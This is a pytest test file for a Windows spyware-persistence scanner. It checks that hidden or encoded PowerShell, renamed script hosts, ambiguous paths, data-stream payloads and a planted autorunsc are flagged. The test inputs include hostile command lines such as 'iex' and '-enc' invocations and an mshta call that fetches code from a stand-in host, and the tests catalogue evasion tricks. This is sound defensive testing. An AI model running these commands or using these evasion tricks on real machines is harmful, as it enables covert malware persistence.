"""Four ways a spy program could hide from spyscan, or have it start a planted tool."""
import os
import re
import shutil
import time
from pathlib import Path
from types import SimpleNamespace

import pefile
import pytest

from spyscan import pipeline, powershell, service
from spyscan.allowlist import Allowlist, host_name
from spyscan.collectors import autoruns, services_tasks
from spyscan.collectors import autostart_native as native
from spyscan.collectors.base import ScanContext, exe_from_command
from spyscan.enrich import hashing, signature
from spyscan.facts import Fact
from spyscan.pipeline import build_findings
from spyscan.proc import is_admin
from spyscan.rules.ioc import IOCMatcher

MS = {"signed": True, "verified": True, "trusted_ms": True, "status": "Valid",
      "signer": "CN=Microsoft Windows"}
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
windows = pytest.mark.skipif(os.name != "nt", reason="Windows files and signatures")


# 1. a path is judged as the file Windows would open
def test_only_percent_names_are_filled_in(monkeypatch, tmp_path):
    monkeypatch.setenv("SPYSCAN_X", "real")
    for folder in ("$SPYSCAN_X", "${SPYSCAN_X}", "real"):
        (tmp_path / folder).mkdir()
        (tmp_path / folder / "a.exe").write_bytes(b"x")
    for folder in ("$SPYSCAN_X", "${SPYSCAN_X}"):
        p = str(tmp_path / folder / "a.exe")
        assert signature.resolve_image(p) == p
    assert Path(signature.resolve_image(str(tmp_path / "%SPYSCAN_X%" / "a.exe"))) == (
        tmp_path / "real" / "a.exe")
    assert signature.resolve_image(str(tmp_path / "%SPYSCAN_NOT_SET%" / "a.exe")) == ""


def test_a_folder_literally_named_like_a_variable(monkeypatch, tmp_path):
    monkeypatch.setenv("SPYSCAN_X", "real")
    (tmp_path / "%SPYSCAN_X%").mkdir()
    literal = tmp_path / "%SPYSCAN_X%" / "a.exe"
    literal.write_bytes(b"implant")
    assert signature.resolve_image(str(literal)) == str(literal)
    # a signed file where the filled-in name points: nobody can say which one runs
    (tmp_path / "real").mkdir()
    (tmp_path / "real" / "a.exe").write_bytes(b"signed")
    assert signature.files_named(str(literal)) == [str(literal), str(tmp_path / "real" / "a.exe")]


# 2. Microsoft's PowerShell does not vouch for the script it is handed
def _judge(command, *, task, first_look, signer=lambda p: MS):
    if task:
        facts = services_tasks._parse_tasks(
            f'TaskName,Task To Run\r\n\\T,"{command}"\r\n'.encode())
    else:
        facts = services_tasks._parse_services(
            f'Name,DisplayName,PathName\r\nS,S,"{command}"\r\n'.encode())
    found, = build_findings([], facts, IOCMatcher([], []), signer=signer,
                            allowlist=Allowlist(), log=lambda *a: None, first_look=first_look)
    return found


@pytest.mark.parametrize("task", [True, False], ids=["task", "service"])
@pytest.mark.parametrize("first_look", [True, False], ids=["first-look", "with-baseline"])
@pytest.mark.parametrize("args", [
    "-w hidden -c iex(gc x)", "-WindowStyle Hidden -File x.ps1", "/w hidden -f x.ps1",
    "-windowstyle:hidden -f x.ps1", "-w h -f x.ps1", "-nop -w hid -c iex(x)", "-w 1 -c iex(x)",
    "-ep bypass -w 'hidden' -f x.ps1", "-enc SQBFAFgA", "-encod SQBFAFgA", "/e SQBFAFgA",
    r"-f C:\Users\Public\x.ps1"])
def test_a_hidden_script_is_shown(task, first_look, args):
    assert _judge(f"{PS} {args}", task=task, first_look=first_look).bucket == "REVIEW"


@pytest.mark.parametrize("first_look", [True, False], ids=["first-look", "with-baseline"])
@pytest.mark.parametrize("command,names", [
    (r"%ComSpec% /c C:\Users\Public\x.bat", ["cmd"]),
    (r'""C:\Windows\System32\cmd.exe""/c C:\Users\Public\x.bat', ["cmd"]),
    (PS + " -w hidden -f x.ps1", []),
    (r"C:\Tools\updater.exe -w hidden -f x.ps1", ["powershell"]),       # a renamed copy
    (r"C:\Tools\updater.exe /c C:\Users\Public\x.bat", ["cmd"])])
def test_a_disguised_script_host_is_shown(monkeypatch, command, names, first_look):
    monkeypatch.setenv("ComSpec", r"C:\Windows\System32\cmd.exe")
    monkeypatch.setitem(MS, "file_names", names)
    assert _judge(command, task=True, first_look=first_look).bucket == "REVIEW"


@windows
def test_a_renamed_program_still_tells_its_name(tmp_path):
    system = Path(os.environ["SystemRoot"], "System32")
    for real, name in (("cmd.exe", "cmd"), ("rundll32.exe", "rundll32"),
                       (r"WindowsPowerShell\v1.0\powershell.exe", "powershell")):
        shutil.copyfile(system / real, tmp_path / "updater.exe")
        for path in (system / real, tmp_path / "updater.exe"):
            said = signature.authenticode(str(path))
            assert said["trusted_ms"] and name in said["file_names"], path
    # a language file beside a renamed copy may claim anything: it is not signed
    (tmp_path / "en-US").mkdir()
    shutil.copyfile(system / "en-US" / "where.exe.mui", tmp_path / "en-US" / "updater.exe.mui")
    assert "powershell" in signature.authenticode(str(tmp_path / "updater.exe"))["file_names"]


@pytest.mark.parametrize("name", ["pwsh.dll", "PowerShell.EXE.MUI", "pwsh", r"C:\x\pwsh.exe"])
def test_every_way_powershell_names_itself(name):
    assert host_name(name) in ("pwsh", "powershell")


@pytest.mark.parametrize("command", [
    r"powershell -w hidden -c C:\ProgramData\x.exe", r"cmd /c C:\ProgramData\x.exe",
    r"cmd /c C:\ProgramData\x.exe -q", r"%ComSpec% /c C:\ProgramData\x.exe",
    r"%SystemRoot%\System32\cmd /c C:\ProgramData\x.exe",
    r"C:\Program Files\PowerShell\7\pwsh -w hidden -c C:\ProgramData\x.exe"])
def test_what_a_bare_host_name_runs_is_not_taken_for_the_program(monkeypatch, command):
    monkeypatch.setenv("ComSpec", r"C:\Windows\System32\cmd.exe")
    for first_look in (True, False):
        assert _judge(command, task=True, first_look=first_look).bucket == "REVIEW"
    process = Fact("processes", "k", "process", "x", {"exe": r"C:\Windows\System32\cmd.exe"}, None,
                   {"cmdlines": [command], "parents": ["a"]})
    monkeypatch.setitem(MS, "file_names", ["cmd"])
    found, = build_findings([], [process], IOCMatcher([], []), signer=lambda p: MS,
                            allowlist=Allowlist(), log=lambda *a: None)
    assert not found.fact.attrs.get("allowlisted")


@pytest.mark.parametrize("command", [
    "mshta http://host.test/cmd", r"powershell C:\ProgramData\cmd", r"rundll32 \\srv\share\cmd",
    r"wscript C:\ProgramData\a\powershell /b", r"C:\Windows\System32\mshta http://host.test/a/cmd"])
def test_a_payload_named_after_a_script_host_does_not_hide_itself(command):
    run = native._parse_run([("HKCU", "native", "Run", "v", command)])
    for first_look in (True, False):
        found, = build_findings([], run, IOCMatcher([], []), signer=lambda p: MS,
                                allowlist=Allowlist(), log=lambda *a: None, first_look=first_look)
        assert found.bucket == "REVIEW", command
        assert _judge(command, task=True, first_look=first_look).bucket == "REVIEW"


def test_the_first_script_host_in_a_command_is_the_one_that_runs():
    found = _judge(r"C:\Windows\System32\wscript data/x/cmd", task=True, first_look=False)
    assert not found.fact.attrs.get("allowlisted")


@pytest.mark.parametrize("exe,names,command", [
    (r"C:\Tools\updater.exe", ["powershell"], r"C:\Tools\updater -w hidden -c C:\ProgramData\x.exe"),
    (r"C:\Tools\updater.exe", ["powershell"], r"%TOOLS%\updater C:\ProgramData\cmd"),
    (r"C:\Windows\System32\forfiles.exe", ["forfiles"],
     r"C:\Windows\System32\forfiles /p C:\Windows /c C:\ProgramData\x.exe")])
def test_a_full_path_without_exe_does_not_hide_what_follows(monkeypatch, exe, names, command):
    monkeypatch.setitem(MS, "file_names", names)
    facts = [Fact("processes", "p", "process", "x", {"exe": exe}, None, {"cmdlines": [command], "parents": ["a"]}),
             Fact("autoruns", "k", "autostart", "x", {"entry": "x", "image_path": exe, "verified": True,
                  "signer": "Microsoft Windows", "launch_string": command})]
    for found in build_findings([], facts, IOCMatcher([], []), signer=lambda p: MS,
                                allowlist=Allowlist(), log=lambda *a: None):
        assert not found.fact.attrs.get("allowlisted"), found.fact.kind


def test_a_longer_path_of_any_type_counts(tmp_path):
    (tmp_path / "a.exe").write_bytes(b"signed")
    (tmp_path / "a.exe d").mkdir()
    (tmp_path / "a.exe d" / "b.bat").write_bytes(b"x")
    found = _judge(str(tmp_path / "a.exe d" / "b.bat") + " -q", task=True, first_look=True,
                   signer=lambda p: MS if p.endswith(".exe") else {"signed": None, "status": "unknown"})
    assert not found.fact.attrs.get("allowlisted")


@pytest.mark.parametrize("sep", [",", ";", ", ", "; "])
def test_both_readings_of_a_comma_count(tmp_path, sep):
    longer = tmp_path / f"a.exe{sep}d" / "b.exe"
    longer.parent.mkdir()
    longer.write_bytes(b"x")
    (tmp_path / "a.exe").write_bytes(b"x")
    run = native._parse_run([("HKCU", "native", "Run", "v", str(longer))])
    for good in (tmp_path / "a.exe", longer):
        found, = build_findings([], run, IOCMatcher([], []), signer=_only_signed(good),
                                allowlist=Allowlist(), log=lambda *a: None, first_look=True)
        assert found.bucket == "REVIEW" and found.fact.attrs["signed"] is False


def _two_files(tmp_path):
    (tmp_path / "a.exe").write_bytes(b"x")
    (tmp_path / "a.exe d").mkdir()
    (tmp_path / "a.exe d" / "b.exe").write_bytes(b"x")
    return rf"{tmp_path}\a.exe d\b.exe", str(tmp_path / "a.exe"), str(tmp_path / "a.exe d" / "b.exe")


@pytest.mark.parametrize("decoy", ["NotSigned", "unanswered"])
@pytest.mark.parametrize("bad", [0, 1], ids=["first", "second"])
def test_defender_sees_every_file_an_entry_can_mean(tmp_path, bad, decoy):
    command, *files = _two_files(tmp_path)
    vendor = {**MS, "trusted_ms": False, "signer": "CN=Vendor"}
    facts = services_tasks._parse_services(f'Name,DisplayName,PathName\r\nS,S,"{command}"\r\n'.encode())
    for defender_max in (1, 10):              # the files of one entry count as one scan
        found, = build_findings(
            [], facts, IOCMatcher([], []), allowlist=Allowlist(), log=lambda *a: None, first_look=True,
            signer=lambda p: vendor if p == files[bad] else {
                "signed": False if decoy == "NotSigned" else None, "status": decoy},
            defender=lambda p: {"defender_hit": p == files[bad], "threat": "X" * (p == files[bad]),
                                "scanned": p == files[bad]}, defender_max=defender_max)
        a = found.fact.attrs
        assert a["defender_hit"] and a["threat"] == "X" and found.bucket != "INFO"


def test_defender_scans_a_program_once_however_many_entries_run_it():
    tasks = [rf"{PS} -w hidden -f C:\ProgramData\{n}.ps1" for n in range(6)] + [r"C:\Vendor\helper.exe"]
    rows = "".join(f'\\T{n},"{c}"\r\n' for n, c in enumerate(tasks))
    asked = []

    def defender(p):
        asked.append(p)
        return {"defender_hit": p == r"C:\Vendor\helper.exe", "threat": "X", "scanned": True}
    found = build_findings([], services_tasks._parse_tasks(f"TaskName,Task To Run\r\n{rows}".encode()),
                           IOCMatcher([], []), signer=lambda p: MS, allowlist=Allowlist(),
                           log=lambda *a: None, first_look=True, defender=defender, defender_max=2)
    assert sorted(asked) == [r"C:\Vendor\helper.exe", PS]
    assert not any(f.fact.attrs.get("defender_over_limit") for f in found)
    helper, = (f for f in found if f.fact.attrs["task_to_run"] == tasks[-1])
    assert helper.fact.attrs["defender_hit"] and helper.bucket != "INFO"


@pytest.mark.parametrize("files", [2, 9])
def test_a_file_defender_did_not_answer_for_is_said(tmp_path, files):
    command = str(tmp_path / "a.exe")
    for _ in range(files):
        Path(command).write_bytes(b"x")
        command += " x.exe"

    def defender(p):
        if files == 2 and p.endswith(" x.exe"):
            raise OSError("odd")
        return {"defender_hit": False, "threat": "", "scanned": True}
    facts = services_tasks._parse_tasks(f'TaskName,Task To Run\r\n\\T,"{command}"\r\n'.encode())
    found, = build_findings([], facts, IOCMatcher([], []), signer=lambda p: MS, allowlist=Allowlist(),
                            log=lambda *a: None, first_look=True, defender=defender)
    assert found.fact.attrs["defender_unanswered"]


def test_one_file_that_cannot_be_asked_about_does_not_hide_the_other(tmp_path):
    command, one, _two = _two_files(tmp_path)

    def signer(p):
        if p != one:
            raise OSError("odd")
        return _only_signed()(p)
    found = _judge(command, task=True, first_look=True, signer=signer)
    assert found.bucket == "REVIEW" and found.fact.attrs["signed"] is False


def test_every_file_adds_its_own_names_and_none_its_hash(tmp_path, monkeypatch):
    command, one, _two = _two_files(tmp_path)
    monkeypatch.setattr(hashing, "sha256", lambda p: "ab")
    facts = services_tasks._parse_tasks(f'TaskName,Task To Run\r\n\\T,"{command}"\r\n'.encode())
    found, = build_findings([], facts, IOCMatcher([], []), log=lambda *a: None,
                            signer=lambda p: {**MS, "file_names": ["cmd"] if p == one else ["other"]},
                            allowlist=Allowlist(sha256=["ab"]))
    assert found.fact.attrs["file_names"] == ["cmd", "other"]
    assert not found.fact.attrs.get("allowlisted")


def _verified_by_autorunsc(image, command):
    return Fact("autoruns", "k", "autostart", "x", {
        "entry": "x", "image_path": image, "verified": True, "signer": "Microsoft Windows",
        "launch_string": command})


@pytest.mark.parametrize("max_enrich", [0, 50], ids=["past-the-limit", "within"])
@pytest.mark.parametrize("failure", [None, OSError("odd")], ids=["unreadable", "error"])
def test_autorunsc_does_not_vouch_for_a_program_that_cannot_be_read(monkeypatch, max_enrich, failure):
    def own_names(p):
        if failure:
            raise failure
    monkeypatch.setattr(signature, "own_names", own_names)
    entry = _verified_by_autorunsc(r"C:\Tools\updater.exe", r"C:\Tools\updater.exe /c C:\Windows\x.bat")
    found, = build_findings([], [entry], IOCMatcher([], []), max_enrich=max_enrich,
                            signer=lambda p: {"signed": None, "status": signature.UNANSWERED},
                            allowlist=Allowlist(), log=lambda *a: None)
    assert found.bucket == "REVIEW" and not found.fact.attrs.get("allowlisted")


def test_autorunsc_vouches_for_one_file_only(tmp_path):
    (tmp_path / "a.exe").write_bytes(b"x")
    longer = tmp_path / "a.exe,d" / "b.exe"
    longer.parent.mkdir()
    longer.write_bytes(b"x")
    found, = build_findings([], [_verified_by_autorunsc(str(longer), str(longer))], IOCMatcher([], []),
                            signer=lambda p: {"signed": None, "status": "error"},
                            allowlist=Allowlist(), log=lambda *a: None)
    assert not found.fact.attrs.get("allowlisted")


def test_a_longer_path_counts_in_a_run_key_too(tmp_path):
    (tmp_path / "a.exe").write_bytes(b"x")
    (tmp_path / "a.exe, d").mkdir()
    (tmp_path / "a.exe, d" / "b.bat").write_bytes(b"x")
    run = native._parse_run([("HKCU", "native", "Run", "v", rf"{tmp_path}\a.exe, d\b.bat")])
    found, = build_findings([], run, IOCMatcher([], []), signer=_only_signed(tmp_path / "a.exe"),
                            allowlist=Allowlist(), log=lambda *a: None, first_look=True)
    assert found.bucket == "REVIEW" and found.fact.attrs["signed"] is False


@pytest.mark.parametrize("rest,bucket", [("-f x.ps1", "INFO"), ("-nop " * 500 + "-enc SQBFAFgA", "REVIEW"),
                                         ("-f x.ps1 " + "-a b " * 600, "INFO"),
                                         # cut inside a word, "-configurationname" must not read as "-c"
                                         ("-nop " * 399 + "   -configurationname x -w hidden -f x.ps1", "REVIEW"),
                                         ("-nop " * 399 + "  -configurationname x -w hidden -f x.ps1", "REVIEW"),
                                         ("-nop " * 399 + " -configurationname x -w hidden -f x.ps1", "REVIEW")])
def test_padding_does_not_hide_a_switch(rest, bucket):
    assert _judge(f"{PS} {rest}", task=True, first_look=True).bucket == bucket


def test_too_many_words_to_try_are_not_called_good(tmp_path):
    (tmp_path / "a.exe").write_bytes(b"x")
    for words, good in ((40, True), (400, False)):
        run = native._parse_run([("HKCU", "native", "Run", "v", str(tmp_path / "a.exe") + " d" * words)])
        run[0].attrs["from_temp"] = False
        found, = build_findings([], run, IOCMatcher([], []), signer=_only_signed(tmp_path / "a.exe"),
                                allowlist=Allowlist(), log=lambda *a: None, first_look=True)
        assert (found.fact.attrs["signed"] is True) == good


def test_a_file_named_like_the_whole_command_does_not_vouch(tmp_path):
    (tmp_path / "a.exe").write_bytes(b"x")
    command = str(tmp_path / "a.exe") + " d" * 70
    Path(command).write_bytes(b"signed")
    run = native._parse_run([("HKCU", "native", "Run", "v", command)])
    found, = build_findings([], run, IOCMatcher([], []), signer=lambda p: MS if os.path.isfile(p) else {
        "signed": None, "status": "error"}, allowlist=Allowlist(), log=lambda *a: None, first_look=True)
    assert not found.fact.attrs.get("allowlisted")


def test_a_path_longer_than_windows_allows_is_not_looked_up(monkeypatch):
    monkeypatch.setenv("SPYSCAN_X", "x" * 30_000)
    monkeypatch.setattr(signature.os.path, "isfile", lambda p: len(p) > 32_767 and pytest.fail("looked up"))
    assert signature.files_named("C:\\" + "%SPYSCAN_X%" * 2 + "\\a.exe") == []


@windows
def test_one_file_spelled_two_ways_is_one_scan(tmp_path):
    (tmp_path / "Kit.exe").write_bytes(b"x")
    rows = f'\\T0,"{tmp_path / "Kit.exe"}"\r\n\\T1,"{tmp_path / "KIT.EXE"}"\r\n'
    asked = []

    def defender(p):
        asked.append(p)
        return {"defender_hit": True, "threat": "X", "scanned": True}
    found = build_findings([], services_tasks._parse_tasks(f"TaskName,Task To Run\r\n{rows}".encode()),
                           IOCMatcher([], []), signer=lambda p: MS, allowlist=Allowlist(), log=lambda *a: None,
                           defender=defender, defender_max=1)
    assert len(asked) == 1 and all(f.fact.attrs["defender_hit"] for f in found)


@windows
def test_a_program_hidden_in_a_files_stream_is_scanned_itself(tmp_path):
    host = tmp_path / "a.exe"
    host.write_bytes(b"x")
    hidden = f"{host}:b.exe"
    with open(hidden, "wb") as f:
        f.write(b"x")
    run = native._parse_run([("HKCU", "native", "Run", "a", str(host)), ("HKCU", "native", "Run", "b", hidden)])
    asked = []

    def defender(p):
        asked.append(p)
        return {"defender_hit": p == hidden, "threat": "X", "scanned": True}
    found = build_findings([], run, IOCMatcher([], []), signer=lambda p: MS, allowlist=Allowlist(),
                           log=lambda *a: None, defender=defender)
    assert sorted(asked) == [str(host), hidden]
    assert {f.fact.attrs["entry"]: f.fact.attrs["defender_hit"] for f in found} == {"a": False, "b": True}


def test_files_without_an_id_are_told_apart_by_name(tmp_path, monkeypatch):
    # some network drives give every file the id 0
    monkeypatch.setattr(pipeline.os, "stat", lambda p: SimpleNamespace(st_dev=1, st_ino=0))
    assert pipeline._file_id("a.exe") != pipeline._file_id("b.exe")


def test_a_signer_that_fails_is_said_to_have_given_no_answer(monkeypatch):
    def fails(p):
        raise OSError("odd")
    monkeypatch.setattr(signature, "authenticode", fails)
    assert pipeline._default_signer("a.exe")["status"] == signature.UNANSWERED


def test_defender_answers_for_the_very_file_it_was_given(tmp_path):
    clean, bad = tmp_path / "kit.exe", tmp_path / "\u212ait.exe"       # the Kelvin sign: lower() makes it a k
    rows = ""
    for n, f in enumerate((clean, bad)):
        f.write_bytes(b"x")
        rows += f'\\T{n},"{f}"\r\n'
    found = build_findings([], services_tasks._parse_tasks(f"TaskName,Task To Run\r\n{rows}".encode()),
                           IOCMatcher([], []), signer=lambda p: MS, allowlist=Allowlist(), log=lambda *a: None,
                           defender=lambda p: {"defender_hit": p == str(bad), "threat": "X", "scanned": True})
    assert [f.fact.attrs["defender_hit"] for f in sorted(found, key=lambda f: f.fact.label)] == [False, True]


@pytest.mark.parametrize("word", ["d", "d\\", "a.exe", "powershell", "x\\cmd", "-w", '"', "%X%", "a.exe,", ".exe/c", "/c@pwsh -e:x"])
@pytest.mark.parametrize("start", [r"C:\Windows\System32\cmd.exe", "powershell", r"C:\x\y", ""])
def test_a_huge_command_line_does_not_stall_a_scan(start, word):
    command = f"{start} " + f"{word} " * (200_000 // (len(word) + 1))
    facts = native._parse_run([("HKCU", "native", "Run", "v", command)]) + [
        Fact("s", "t", "scheduled_task", "t", {"task_to_run": command}),
        Fact("p", "p", "process", "p", {"exe": r"C:\x\d.exe"}, None, {"cmdlines": [command], "parents": ["a"]})]
    before = time.perf_counter()
    build_findings([], facts, IOCMatcher([], []), signer=lambda p: MS, allowlist=Allowlist(),
                   log=lambda *a: None, first_look=True)
    assert time.perf_counter() - before < 3


@windows
def test_a_program_whose_names_cannot_be_read_is_not_called_good(monkeypatch):
    def broken(*a, **k):
        raise pefile.PEFormatError("odd")
    cmd = str(Path(os.environ["SystemRoot"], "System32", "cmd.exe"))
    monkeypatch.setattr(pefile, "PE", broken)
    assert signature.authenticode(cmd)["status"] == signature.UNANSWERED
    assert not signature.authenticode(cmd)["trusted_ms"]
    script = Path(os.environ["SystemRoot"], "System32", "gathernetworkinfo.vbs")
    if script.exists():                       # signed, but no program: it has no such names
        assert signature.own_names(str(script)) == []


def test_a_renamed_host_loses_the_pass_autorunsc_gave_it(monkeypatch):
    monkeypatch.setitem(MS, "file_names", ["powershell"])
    entry = Fact("autoruns", "k", "autostart", "x", {
        "entry": "x", "image_path": r"C:\Tools\updater.exe", "verified": True,
        "signer": "Microsoft Windows", "launch_string": r"C:\Tools\updater.exe -w hidden -f x.ps1"})
    found, = build_findings([], [entry], IOCMatcher([], []), signer=lambda p: MS,
                            allowlist=Allowlist(), log=lambda *a: None, first_look=True)
    assert found.bucket == "REVIEW" and not found.fact.attrs.get("allowlisted")


@pytest.mark.parametrize("task", [True, False], ids=["task", "service"])
def test_a_signed_file_beside_a_spaced_folder_does_not_vouch(tmp_path, task):
    (tmp_path / "a.exe").write_bytes(b"signed")
    (tmp_path / "a.exe d").mkdir()
    (tmp_path / "a.exe d" / "b.exe").write_bytes(b"implant")
    command = str(tmp_path / "a.exe d" / "b.exe") + " -q"
    found = _judge(command, task=task, first_look=True, signer=_only_signed(tmp_path / "a.exe"))
    assert found.bucket == "REVIEW" and found.fact.attrs["signed"] is False


def _only_signed(*paths):
    return lambda p: MS if p in map(str, paths) else {
        "signed": False, "verified": False, "trusted_ms": False, "status": "NotSigned", "signer": ""}


@pytest.mark.parametrize("answer", ["NotSigned", "error", "unanswered"])
@pytest.mark.parametrize("task", [True, False], ids=["task", "service"])
def test_a_second_file_does_not_hide_what_the_first_one_is(tmp_path, monkeypatch, task, answer):
    monkeypatch.setenv("SPYSCAN_X", "real")
    for name in ("a.exe", "a.exe d/b.exe", "%SPYSCAN_X%/c.exe", "real/c.exe"):
        (tmp_path / name).parent.mkdir(exist_ok=True)
        (tmp_path / name).write_bytes(b"x")
    for command, files in ((rf"{tmp_path}\a.exe d\b.exe", ("a.exe", r"a.exe d\b.exe")),
                           (rf"{tmp_path}\%SPYSCAN_X%\c.exe", (r"%SPYSCAN_X%\c.exe", r"real\c.exe"))):
        for bad in files:                       # whichever of the two it is
            def signer(p):
                if p != rf"{tmp_path}\{bad}":
                    return MS
                return {"signed": False if answer == "NotSigned" else None, "verified": None,
                        "trusted_ms": False, "status": answer, "signer": ""}
            found = _judge(command, task=task, first_look=True, signer=signer)
            assert not found.fact.attrs.get("allowlisted"), (command, bad)
            assert answer != "NotSigned" or found.bucket == "REVIEW", (command, bad)
        assert _judge(command, task=task, first_look=True).fact.attrs["allowlisted"]


def test_too_many_files_are_not_called_good(tmp_path):
    command = str(tmp_path / "a.exe")
    for _ in range(12):
        Path(command).write_bytes(b"x")
        command += " x.exe"
    asked = []
    found = _judge(command, task=True, first_look=True, signer=lambda p: asked.append(p) or MS)
    assert len(asked) <= 8 and not found.fact.attrs.get("allowlisted")


def test_a_renamed_host_past_the_limit_loses_its_pass_too(monkeypatch):
    monkeypatch.setattr(signature, "own_names", lambda p: ["cmd"])
    entry = Fact("autoruns", "k", "autostart", "x", {
        "entry": "x", "image_path": r"C:\Tools\updater.exe", "verified": True,
        "signer": "Microsoft Windows", "launch_string": r"C:\Tools\updater.exe /c C:\Users\Public\x.bat"})
    found, = build_findings([], [entry], IOCMatcher([], []), signer=lambda p: MS, max_enrich=0,
                            allowlist=Allowlist(), log=lambda *a: None, first_look=True)
    assert found.bucket == "REVIEW" and not found.fact.attrs.get("allowlisted")


@pytest.mark.parametrize("command", [
    r"C:\Windows\System32\svchost.exe -k netsvcs -p", r"C:\Windows\System32\defrag.exe -c -h",
    PS])
def test_windows_own_programs_stay_known_good(command):
    for task in (True, False):
        found = _judge(command, task=task, first_look=False)
        assert found.score == 0 and found.fact.attrs["allowlisted"]


@pytest.mark.parametrize("args", [
    "/c powershell -w h -c iex(x)", "/c @powershell -w hidden -f x.ps1",
    "/cpowershell -w hidden -f x.ps1", "/c (pwsh -w hidden -f x.ps1)", "/c start /min pwsh.exe -nop -enc SQBFAFgA",
    r"/c C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -e SQBFAFgA"])
def test_a_hidden_script_started_through_cmd_is_shown(args):
    found = _judge(rf"C:\Windows\System32\cmd.exe {args}", task=True, first_look=True)
    assert found.bucket == "REVIEW"


@pytest.mark.parametrize("args", [
    '"-w" hidden -f x.ps1', '-w " hidden" -f x.ps1', '"-enc" SQBFAFgA',
    '-ExecutionPolicy "Bypass " -w hidden -f x.ps1'])
def test_quotes_do_not_hide_a_switch(args):
    run = native._parse_run([("HKCU", "native", "Run", "v", f"{PS} {args}")])
    found, = build_findings([], run, IOCMatcher([], []), signer=lambda p: MS,
                            allowlist=Allowlist(), log=lambda *a: None, first_look=True)
    assert found.bucket == "REVIEW"


@pytest.mark.parametrize("flag", ["-e", "-ec", "-en", "-enc", "-encodedcommand"])
def test_an_encoded_script_is_shown_whatever_host_passes_it_on(flag):
    found = _judge(rf"C:\Windows\System32\cmd.exe /c %P% {flag} SQBFAFgA", task=True, first_look=True)
    assert found.bucket == "REVIEW"


@pytest.mark.parametrize("command", [
    r"forfiles /p C:\Windows /c C:\ProgramData\x.exe", r"msiexec /i C:\ProgramData\x.exe"])
def test_a_program_named_without_exe_does_not_vouch_for_the_one_it_starts(command):
    for task in (True, False):
        found = _judge(command, task=task, first_look=False)
        assert found.bucket == "REVIEW" and not found.fact.attrs.get("allowlisted")


def test_a_tab_ends_the_program_name():
    assert exe_from_command("cmd\t/c C:\\x\\a.exe") == "cmd"
    # an odd Unicode space is a letter of the name, as it is to Windows
    assert exe_from_command("cmd\u00a0x /c a") == "cmd\u00a0x"
    assert exe_from_command("C:\\x\\cmd\u00a0x /c a") == "C:\\x\\cmd\u00a0x"


def test_a_host_named_by_a_variable(monkeypatch):
    monkeypatch.setenv("ComSpec", r"C:\Windows\System32\cmd.exe")
    assert host_name("%ComSpec%") == "cmd"


@pytest.mark.parametrize("command", [
    r"C:\Windows\System32\cmd.exe /e:on /c C:\Windows\x.cmd",
    r"C:\Windows\System32\cscript.exe /e:vbscript C:\Windows\x.txt",
    PS + r" -NoProfile -File C:\Windows\x.ps1 /env prod -w 1",         # the script's own
    r"C:\Windows\System32\rundll32.exe C:\Windows\System32\x.dll,Run",
    PS + " -ExecutionPolicy Bypass -File C:\\Windows\\x.ps1"])
def test_windows_own_script_tasks_do_not_fill_a_first_look(command):
    assert _judge(command, task=True, first_look=True).bucket == "INFO"


# 3. autorunsc runs only if it is Microsoft's, from a copy nobody else can change
@pytest.fixture
def tool(tmp_path, monkeypatch):
    exe = tmp_path / "autorunsc64.exe"
    exe.write_bytes(b"planted")
    monkeypatch.setattr(autoruns, "_resolve_autorunsc", lambda: exe)
    return exe


@pytest.mark.parametrize("said", [
    {"trusted_ms": False, "file_names": ["sysinternals autoruns"]},
    {"trusted_ms": True, "file_names": ["cmd"]},              # cmd.exe under its name
    {"trusted_ms": True}])
def test_a_planted_autorunsc_is_not_started(tool, tmp_path, monkeypatch, said):
    monkeypatch.setattr(signature, "authenticode", lambda p: said)
    monkeypatch.setattr(autoruns.subprocess, "run", lambda *a, **k: pytest.fail("it ran"))
    # and it does not switch off the built-in autostart check
    monkeypatch.setattr(native, "gather", lambda problems: {"run": [
        ("HKCU", "native", "Run", "x", r"C:\x\a.exe")]})
    assert _collect(monkeypatch, tmp_path) == (["x"], [str(tool)])


def _collect(monkeypatch, root):
    """The two autostart collectors in a scan: entries found, files named as not started."""
    monkeypatch.setattr(native, "other_desktop_user", lambda: "")
    monkeypatch.setattr(service, "COLLECTORS",
                        [autoruns.AutorunsCollector(), native.AutostartNativeCollector()])
    ctx = ScanContext(root=root, now=0.0)
    facts = service.collect_all(ctx, log=lambda *a: None)
    return ([f.attrs["entry"] for f in facts],
            [p.split(": ", 1)[1].split(" is not proven")[0] for p in ctx.problems])


@windows
def test_the_file_that_was_checked_is_the_file_that_runs(tool, monkeypatch):
    seen = []

    def checked(path):
        seen.append(Path(path))
        return True

    def run(argv, **kw):
        exe = Path(argv[0])
        assert exe == seen[-1] and exe.parent != tool.parent
        assert Path(kw["cwd"]) == exe.parent               # nor a DLL from the folder of the scan
        for change in (lambda: exe.write_bytes(b"swapped"), exe.unlink,
                       lambda: exe.rename(exe.with_name("b.exe")),
                       lambda: exe.parent.rename(exe.parent.with_name("moved"))):
            with pytest.raises(PermissionError):
                change()
        assert exe.read_bytes() == b"planted"
        return type("R", (), {"stdout": b"ok"})
    monkeypatch.setattr(autoruns, "microsofts_own", checked)
    monkeypatch.setattr(autoruns.subprocess, "run", run)
    assert autoruns.gather() == b"ok"
    assert not seen[-1].parent.exists()                       # nothing left behind


def test_the_real_autorunsc_is_accepted(tool, monkeypatch):
    monkeypatch.setattr(signature, "authenticode", lambda p: {
        "trusted_ms": True, "file_names": ["sysinternals autoruns", "autoruns"]})
    monkeypatch.setattr(autoruns.subprocess, "run", lambda *a, **k: type("R", (), {
        "stdout": b"Entry Location,Entry,Image Path\r\nRun,real,C:/a.exe\r\n"}))
    monkeypatch.setattr(native, "gather", lambda problems: pytest.fail("reported twice"))
    assert _collect(monkeypatch, tool.parent) == (["real"], [])
    monkeypatch.setattr(autoruns, "_SIZE_LIMIT", 3)            # smaller than the file
    with pytest.raises(PermissionError):
        autoruns.gather()


@windows
def test_another_microsoft_program_under_its_name_is_refused(tool):
    shutil.copyfile(Path(os.environ["SystemRoot"], "System32", "cmd.exe"), tool)
    assert signature.authenticode(str(tool))["trusted_ms"]
    with pytest.raises(PermissionError):
        autoruns.gather()


@windows
@pytest.mark.parametrize("admin", [True, False])
def test_an_elevated_scan_keeps_its_copy_where_only_administrators_write(monkeypatch, admin):
    monkeypatch.setattr(autoruns, "is_admin", lambda: admin)
    made = []
    monkeypatch.setattr(autoruns, "_admin_folder", lambda: made.append(1) or _Folder())
    with autoruns._private_folder():
        pass
    assert bool(made) is admin


class _Folder:
    def __enter__(self):
        return "x"

    def __exit__(self, *e):
        pass


